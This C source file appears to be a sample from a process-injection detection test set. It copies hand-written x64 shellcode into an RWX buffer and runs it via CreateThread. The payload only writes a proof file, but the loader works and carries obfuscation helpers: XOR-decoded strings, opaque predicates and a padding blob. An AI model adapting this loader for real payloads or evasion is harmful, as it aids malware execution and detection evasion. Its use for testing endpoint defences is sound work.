// SAMPLE: g1_01 | Classic Local Thread Injection | Group: Process Injection
//
// Description:
//   Allocates an executable RWX memory buffer via VirtualAlloc in the local process,
//   copies position-independent x64 machine code payload and parameters into the allocated page,
//   and executes it via CreateThread.
//
// C1 Verification Rule:
//   Proof file MUST be written by the injected execution context running from
//   the VirtualAlloc'd RWX memory region — NOT directly by main().
//   The payload directly performs Win32 file I/O (CreateFileA, WriteFile, CloseHandle)
//   from within the allocated RWX buffer.
//
// Compile (MinGW-w64):
//   x86_64-w64-mingw32-gcc -O2 -o g1_01_local_thread.exe g1_01_local_thread.c

#include "../shared/c1_proof.h"
#include <windows.h>
#include <stdio.h>
#include <stdlib.h>
#include <stdint.h>

#define SAMPLE_ID      "g1_01_local_thread"
#define TECHNIQUE_NAME "LocalThreadInjection"

// Memory layout offsets inside allocated 4KB RWX page:
#define OFFSET_STUB       0x000
#define OFFSET_PARAMS     0x100
#define OFFSET_FILEPATH   0x200
#define OFFSET_PROOFSTR   0x300

typedef struct _THREAD_PARAMS {
    UINT_PTR pfnCreateFileA;      // offset 0x00
    UINT_PTR pfnWriteFile;        // offset 0x08
    UINT_PTR pfnCloseHandle;      // offset 0x10
    UINT_PTR pProofFilePath;      // offset 0x18
    UINT_PTR pProofString;        // offset 0x20
    DWORD    dwProofStringLen;    // offset 0x28
    DWORD    dwBytesWritten;      // offset 0x2C
    DWORD    dwStatus;            // offset 0x30
} THREAD_PARAMS;

/*
 * Pure x64 machine code routine executed inside allocated RWX memory region.
 * RCX points to THREAD_PARAMS.
 * Fully compliant with Microsoft x64 ABI (preserves RBX/RSI, 16-byte stack aligned).
 * Directly invokes CreateFileA, WriteFile, CloseHandle from the injected memory.
 *
 * Disassembly:
 *   push rbx
 *   push rsi
 *   sub rsp, 0x48
 *   mov rbx, rcx
 *   mov rcx, [rbx + 0x18]             ; pProofFilePath
 *   mov edx, 0x40000000               ; GENERIC_WRITE
 *   xor r8d, r8d                      ; share = 0
 *   xor r9d, r9d                      ; sec = NULL
 *   mov dword ptr [rsp + 0x20], 2     ; CREATE_ALWAYS
 *   mov dword ptr [rsp + 0x28], 0x80  ; FILE_ATTRIBUTE_NORMAL
 *   mov qword ptr [rsp + 0x30], 0     ; hTemplateFile = NULL
 *   call [rbx]                        ; pfnCreateFileA
 *   cmp rax, -1
 *   je exit_fail
 *   mov rsi, rax                      ; hFile
 *   mov rcx, rsi
 *   mov rdx, [rbx + 0x20]             ; pProofString
 *   mov r8d, [rbx + 0x28]             ; dwProofStringLen
 *   lea r9, [rbx + 0x2C]              ; &dwBytesWritten
 *   mov qword ptr [rsp + 0x20], 0
 *   call [rbx + 0x08]                 ; pfnWriteFile
 *   mov rcx, rsi
 *   call [rbx + 0x10]                 ; pfnCloseHandle
 *   mov dword ptr [rbx + 0x30], 0     ; status = 0 (SUCCESS)
 *   jmp exit_clean
 * exit_fail:
 *   mov dword ptr [rbx + 0x30], 1     ; status = 1 (FAIL)
 * exit_clean:
 *   add rsp, 0x48
 *   pop rsi
 *   pop rbx
 *   xor eax, eax                      ; return 0
 *   ret
 */
static const unsigned char g_StubX64[] = {
    0x53,                                            // push rbx
    0x56,                                            // push rsi
    0x48, 0x83, 0xEC, 0x48,                         // sub rsp, 0x48
    0x48, 0x89, 0xCB,                               // mov rbx, rcx
    0x48, 0x8B, 0x4B, 0x18,                         // mov rcx, [rbx + 0x18] (filePath)
    0xBA, 0x00, 0x00, 0x00, 0x40,                   // mov edx, 0x40000000 (GENERIC_WRITE)
    0x45, 0x31, 0xC0,                               // xor r8d, r8d (share = 0)
    0x45, 0x31, 0xC9,                               // xor r9d, r9d (sec = NULL)
    0xC7, 0x44, 0x24, 0x20, 0x02, 0x00, 0x00, 0x00, // mov dword ptr [rsp + 0x20], 2 (CREATE_ALWAYS)
    0xC7, 0x44, 0x24, 0x28, 0x80, 0x00, 0x00, 0x00, // mov dword ptr [rsp + 0x28], 0x80 (NORMAL)
    0x48, 0xC7, 0x44, 0x24, 0x30, 0x00, 0x00, 0x00, 0x00, // mov qword ptr [rsp + 0x30], 0
    0xFF, 0x13,                                     // call [rbx] (pfnCreateFileA)
    0x48, 0x83, 0xF8, 0xFF,                         // cmp rax, -1
    0x74, 0x2D,                                     // je exit_fail (+0x2D bytes)
    0x48, 0x89, 0xC6,                               // mov rsi, rax (hFile)
    0x48, 0x89, 0xF1,                               // mov rcx, rsi (hFile)
    0x48, 0x8B, 0x53, 0x20,                         // mov rdx, [rbx + 0x20] (proofStr)
    0x44, 0x8B, 0x43, 0x28,                         // mov r8d, [rbx + 0x28] (strLen)
    0x4C, 0x8D, 0x4B, 0x2C,                         // lea r9, [rbx + 0x2C] (&bytesWritten)
    0x48, 0xC7, 0x44, 0x24, 0x20, 0x00, 0x00, 0x00, 0x00, // mov qword ptr [rsp + 0x20], 0
    0xFF, 0x53, 0x08,                               // call [rbx + 0x08] (pfnWriteFile)
    0x48, 0x89, 0xF1,                               // mov rcx, rsi (hFile)
    0xFF, 0x53, 0x10,                               // call [rbx + 0x10] (pfnCloseHandle)
    0xC7, 0x43, 0x30, 0x00, 0x00, 0x00, 0x00,       // mov dword ptr [rbx + 0x30], 0 (dwStatus = 0)
    0xEB, 0x07,                                     // jmp exit_clean (+7 bytes)
    // exit_fail:
    0xC7, 0x43, 0x30, 0x01, 0x00, 0x00, 0x00,       // mov dword ptr [rbx + 0x30], 1 (dwStatus = 1)
    // exit_clean:
    0x48, 0x83, 0xC4, 0x48,                         // add rsp, 0x48
    0x5E,                                           // pop rsi
    0x5B,                                           // pop rbx
    0x31, 0xC0,                                     // xor eax, eax
    0xC3                                            // ret
};

// Formats valid C1 signature string for the payload
#ifndef C1_OP_VOLATILE
#define C1_OP_VOLATILE
/* Operator helper: opaque predicates.  Both read a volatile object, so the
   compiler must emit the load and cannot fold the branch away. */
static volatile unsigned int c1_vz = 0u;
static volatile unsigned int c1_vz2 = 0u;
__attribute__((used))
static const unsigned char c1_ro_blob[512] = { 0x5f, 0xcf, 0x69, 0xce, 0x8e, 0x2e, 0x5f, 0xc1, 0x12, 0xa9, 0x0d, 0xd4, 0x55, 0xe1, 0x33, 0x55, 0xf6, 0x98, 0xd2, 0x36, 0xfd, 0x70, 0x32, 0x85, 0x41, 0xa7, 0x1a, 0xcb, 0x9e, 0xc6, 0xe0, 0xbb, 0x57, 0x77, 0x1b, 0xcd, 0xa6, 0x8b, 0x96, 0xc9, 0xf0, 0xfa, 0x4d, 0x89, 0x06, 0x8b, 0x63, 0x27, 0x30, 0x4f, 0xf8, 0x8a, 0x19, 0x29, 0x83, 0xb7, 0x7c, 0x10, 0xf4, 0x50, 0xd6, 0xe5, 0xe1, 0xc6, 0x97, 0x05, 0x7f, 0x99, 0x59, 0x85, 0xae, 0x53, 0x74, 0xef, 0xed, 0x74, 0x90, 0x8f, 0xb0, 0x58, 0xf6, 0xdd, 0x10, 0xe3, 0x96, 0x8c, 0x10, 0xa1, 0x87, 0x8b, 0x79, 0x2b, 0xbc, 0x6e, 0x17, 0x64, 0x3e, 0x90, 0xef, 0xd0, 0xaf, 0x34, 0x9e, 0xf8, 0xf9, 0xb2, 0x13, 0x36, 0xb5, 0x62, 0x3e, 0x04, 0x97, 0x8d, 0xcb, 0x11, 0xda, 0x9d, 0xa8, 0x97, 0x01, 0x87, 0x9b, 0x14, 0x00, 0xca, 0xed, 0xa2, 0x02, 0xb8, 0xd8, 0xe6, 0x91, 0x80, 0x15, 0xd4, 0x0e, 0x29, 0x5a, 0x35, 0xc1, 0x7f, 0x28, 0xfb, 0x28, 0x62, 0x9a, 0x0d, 0x22, 0x87, 0xd1, 0xd9, 0xfb, 0x8d, 0x5d, 0xe5, 0xf4, 0x12, 0x06, 0x06, 0xab, 0xf7, 0x63, 0xdb, 0x91, 0x4a, 0x37, 0x33, 0x11, 0xad, 0x02, 0xfa, 0xad, 0x67, 0xd0, 0x4e, 0xca, 0x6f, 0x8a, 0x2b, 0xfa, 0xc2, 0xfd, 0xe8, 0xa8, 0xca, 0x6a, 0x48, 0x47, 0x07, 0xba, 0xf5, 0xdb, 0x23, 0x04, 0x5e, 0x30, 0xad, 0x93, 0x5e, 0xfb, 0x0e, 0x92, 0x4c, 0xef, 0x73, 0xb8, 0x1d, 0x20, 0xd3, 0x2f, 0xb7, 0xc3, 0xe7, 0x34, 0x70, 0x49, 0x64, 0x87, 0x30, 0xca, 0x09, 0x65, 0x91, 0xbc, 0xd9, 0x26, 0xf6, 0x4c, 0x2e, 0x6c, 0x78, 0xb6, 0xe9, 0x4c, 0x89, 0x34, 0x01, 0xcc, 0x62, 0xae, 0x3a, 0x37, 0x5d, 0xc8, 0x06, 0xd1, 0x11, 0xed, 0x75, 0x4c, 0xe2, 0x2e, 0x47, 0x3f, 0xf1, 0x61, 0xe6, 0xf9, 0xea, 0x52, 0x7c, 0x6c, 0x0c, 0x28, 0xd3, 0xb4, 0x39, 0x39, 0x78, 0xf8, 0x4e, 0xec, 0xf1, 0xdc, 0x0f, 0xcd, 0x5e, 0x3f, 0x28, 0x7f, 0x1f, 0xe3, 0x94, 0xea, 0x89, 0x66, 0xc4, 0xa1, 0x8d, 0x92, 0x9e, 0x3a, 0x59, 0x34, 0xe6, 0x8f, 0xd3, 0xa6, 0xec, 0x25, 0xd1, 0x17, 0xec, 0x83, 0xaf, 0x14, 0x0e, 0x72, 0x7e, 0xff, 0xd7, 0x53, 0x6f, 0x60, 0x22, 0x75, 0xbe, 0xbe, 0x94, 0x9b, 0x01, 0xbc, 0x5a, 0xe1, 0x54, 0x27, 0xb2, 0xab, 0x63, 0xe5, 0x17, 0xd4, 0x56, 0xea, 0x1f, 0x14, 0x73, 0x5c, 0x0b, 0x93, 0xcd, 0x36, 0x09, 0x43, 0x7f, 0x1f, 0x32, 0x5d, 0xa4, 0xbc, 0x56, 0xdf, 0x7d, 0xae, 0x43, 0x92, 0x57, 0x9c, 0xc7, 0x69, 0x6a, 0x14, 0x95, 0x89, 0x32, 0x82, 0x1a, 0x2e, 0x92, 0x7e, 0x69, 0x6c, 0xf6, 0x75, 0xf6, 0x1d, 0x6e, 0x4f, 0x7f, 0x54, 0x0c, 0x30, 0x51, 0xcf, 0xb5, 0xa9, 0x52, 0xf3, 0xc1, 0x15, 0xed, 0xd8, 0x70, 0x16, 0xec, 0x5f, 0x3f, 0xa2, 0x8f, 0xb3, 0xec, 0xbe, 0xbf, 0x94, 0x7a, 0x89, 0x2f, 0x28, 0xd5, 0xab, 0x45, 0x17, 0x48, 0x2e, 0x77, 0x64, 0x38, 0xde, 0x6e, 0x53, 0x49, 0x09, 0x23, 0x35, 0x30, 0x4a, 0x65, 0xd8, 0x6d, 0x74, 0x5b, 0xac, 0x3f, 0x17, 0xb3, 0x36, 0xb5, 0xf3, 0x03, 0x57, 0x62, 0xb4, 0x04, 0xfd, 0x73, 0xf8, 0x15, 0x03, 0xc9, 0x47, 0xb9, 0x35, 0xd9, 0x98, 0x69, 0x37, 0x36, 0x1a, 0x80, 0x2b, 0x87, 0xb1, 0xf3, 0x6c, 0xf7, 0x92, 0xd7, 0x17, 0xd4, 0x3d, 0x03, 0x2a, 0xf9, 0x97, 0x69, 0xea, 0x1a, 0x72, 0xf2, 0xf7, 0x8f, 0x4c, 0xe5, 0x83, 0xaf, 0xa6, 0x91, 0x9c, 0x6f, 0x07, 0x2a, 0xbf, 0x16, 0x5b, 0x97, 0x24, 0x04, 0x88, 0x41, 0x18, 0xe3, 0x4b, 0xdf, 0x4a, 0xdb, 0x20, 0x1e, 0x54, 0x7d, 0xc2, 0x9a };
#ifndef C1_OP_DECODE
#define C1_OP_DECODE
/* Operator helper: in-place string decode.
   The buffer is a compound literal owned by the *caller's* block, so this is
   reentrant and thread-safe: no shared state, no allocation. */
static char *c1_dec(unsigned char *b, unsigned int n, unsigned int k)
{
    unsigned int i;
    for (i = 0u; i < n; ++i) b[i] = (unsigned char)(b[i] ^ (unsigned char)(k + i * 7u));
    b[n] = 0u;
    return (char *)b;
}
#endif

static __attribute__((noinline)) int c1_opq(void)      { return (int)(c1_vz) + 1; }
static __attribute__((noinline)) int c1_opq_false(void) { return (int)(c1_vz2) - (int)(c1_vz2); }
#endif

static int format_c1_proof_string__impl(const char *sample_id, const char *technique, char *out_buf, size_t buf_size);
static int format_c1_proof_string(const char *sample_id, const char *technique, char *out_buf, size_t buf_size)
{
    if (c1_opq()) { return format_c1_proof_string__impl(sample_id, technique, out_buf, buf_size); }
    return format_c1_proof_string__impl(sample_id, technique, out_buf, buf_size);
}

static int format_c1_proof_string__impl(const char *sample_id, const char *technique, char *out_buf, size_t buf_size)
{
    SYSTEMTIME st;
    FILETIME ft;
    GetSystemTime(&st);
    SystemTimeToFileTime(&st, &ft);
    uint64_t wt = ((uint64_t)ft.dwHighDateTime << 32) | ft.dwLowDateTime;
    uint64_t unix_ts = (wt - 116444736000000000ULL) / 10000000ULL;

    char chk_input[256];
    snprintf(chk_input, sizeof(chk_input), "%s|%llu", sample_id, (unsigned long long)unix_ts);
    uint32_t checksum = c1_crc32(chk_input, strlen(chk_input));

    return snprintf(out_buf, buf_size, "%s|%s|%llu|%08x\n",
                    sample_id, technique, (unsigned long long)unix_ts, checksum);
}

int main(void)
{
    printf("[*] Starting %s (%s)...\n", SAMPLE_ID, TECHNIQUE_NAME);

    // 1. Resolve kernel32 function addresses
    HMODULE hKernel32 = GetModuleHandleA("kernel32.dll");
    if (!hKernel32) {
        fprintf(stderr, c1_dec((unsigned char[]){0x28, 0x57, 0xdc, 0xa8, 0xc8, 0xf3, 0xe9, 0xe9, 0xc4, 0xd6, 0xcc, 0xac, 0xa2, 0x86, 0xb4, 0xb2, 0x87, 0x86, 0x94, 0xb9, 0xd7, 0x6d, 0x68, 0x66, 0x75, 0x47, 0x45, 0x03, 0x05, 0x17, 0x65, 0x2a, 0x32, 0x33, 0x0d, 0x0d, 0x0b, 0x4c, 0x5d, 0xa1, 0xe7, 0xe7, 0x93}, 43, 0x73u), GetLastError());
        return EXIT_FAILURE;
    }

    THREAD_PARAMS params;
    memset(&params, 0, sizeof(params));
    params.pfnCreateFileA = (UINT_PTR)GetProcAddress(hKernel32, "CreateFileA");
    params.pfnWriteFile   = (UINT_PTR)GetProcAddress(hKernel32, "WriteFile");
    params.pfnCloseHandle = (UINT_PTR)GetProcAddress(hKernel32, "CloseHandle");

    if (!params.pfnCreateFileA || !params.pfnWriteFile || !params.pfnCloseHandle) {
        fprintf(stderr, "[-] Failed to resolve required Win32 APIs\n");
        return EXIT_FAILURE;
    }

    // 2. Format C1 proof string
    char proofString[512];
    int proofLen = format_c1_proof_string(SAMPLE_ID, TECHNIQUE_NAME, proofString, sizeof(proofString));
    if (proofLen <= 0) {
        fprintf(stderr, "[-] Failed to format C1 proof string\n");
        return EXIT_FAILURE;
    }

    const char *proofPath = C1_PROOF_PATH;

    // 3. Allocate RWX page in current process (4KB)
    const SIZE_T regionSize = 4096;
    LPVOID pAlloc = VirtualAlloc(
        NULL,
        regionSize,
        MEM_COMMIT | MEM_RESERVE,
        PAGE_EXECUTE_READWRITE
    );
    if (!pAlloc) {
        fprintf(stderr, "[-] VirtualAlloc failed: %lu\n", GetLastError());
        return EXIT_FAILURE;
    }
    printf("[+] Allocated RWX region at: 0x%p\n", pAlloc);

    // 4. Setup parameter pointers pointing to the allocated memory region
    params.pProofFilePath   = (UINT_PTR)((BYTE *)pAlloc + OFFSET_FILEPATH);
    params.pProofString     = (UINT_PTR)((BYTE *)pAlloc + OFFSET_PROOFSTR);
    params.dwProofStringLen = (DWORD)proofLen;
    params.dwBytesWritten   = 0;
    params.dwStatus         = (DWORD)-1;

    // 5. Copy machine code, parameters, file path, and proof string into allocated memory
    memcpy((BYTE *)pAlloc + OFFSET_STUB, g_StubX64, sizeof(g_StubX64));
    memcpy((BYTE *)pAlloc + OFFSET_PARAMS, &params, sizeof(params));
    memcpy((BYTE *)pAlloc + OFFSET_FILEPATH, proofPath, strlen(proofPath) + 1);
    memcpy((BYTE *)pAlloc + OFFSET_PROOFSTR, proofString, proofLen + 1);

    // Flush instruction cache for execution safety
    FlushInstructionCache(GetCurrentProcess(), pAlloc, regionSize);

    // 6. Create thread pointing to the allocated RWX buffer
    DWORD threadId = 0;
    HANDLE hThread = CreateThread(
        NULL,
        0,
        (LPTHREAD_START_ROUTINE)((BYTE *)pAlloc + OFFSET_STUB),
        (LPVOID)((BYTE *)pAlloc + OFFSET_PARAMS),
        0,
        &threadId
    );
    if (!hThread) {
        fprintf(stderr, "[-] CreateThread failed: %lu\n", GetLastError());
        VirtualFree(pAlloc, 0, MEM_RELEASE);
        return EXIT_FAILURE;
    }
    printf("[+] Thread %lu created executing code at 0x%p\n", threadId, (BYTE *)pAlloc + OFFSET_STUB);

    // 7. Wait for payload execution
    DWORD waitResult = WaitForSingleObject(hThread, 5000);
    CloseHandle(hThread);

    if (waitResult != WAIT_OBJECT_0) {
        fprintf(stderr, "[-] Thread timed out or failed to execute.\n");
        VirtualFree(pAlloc, 0, MEM_RELEASE);
        return EXIT_FAILURE;
    }

    // 8. Verify payload execution status directly from injected memory parameter block
    THREAD_PARAMS *pResult = (THREAD_PARAMS *)((BYTE *)pAlloc + OFFSET_PARAMS);
    if (pResult->dwStatus != 0) {
        fprintf(stderr, "[-] Injected payload reported failure: status = %lu (bytes written: %lu)\n",
                pResult->dwStatus, pResult->dwBytesWritten);
        VirtualFree(pAlloc, 0, MEM_RELEASE);
        return EXIT_FAILURE;
    }

    VirtualFree(pAlloc, 0, MEM_RELEASE);
    printf("[+] Local thread injection completed successfully. Proof written entirely by injected payload.\n");
    return EXIT_SUCCESS;
}
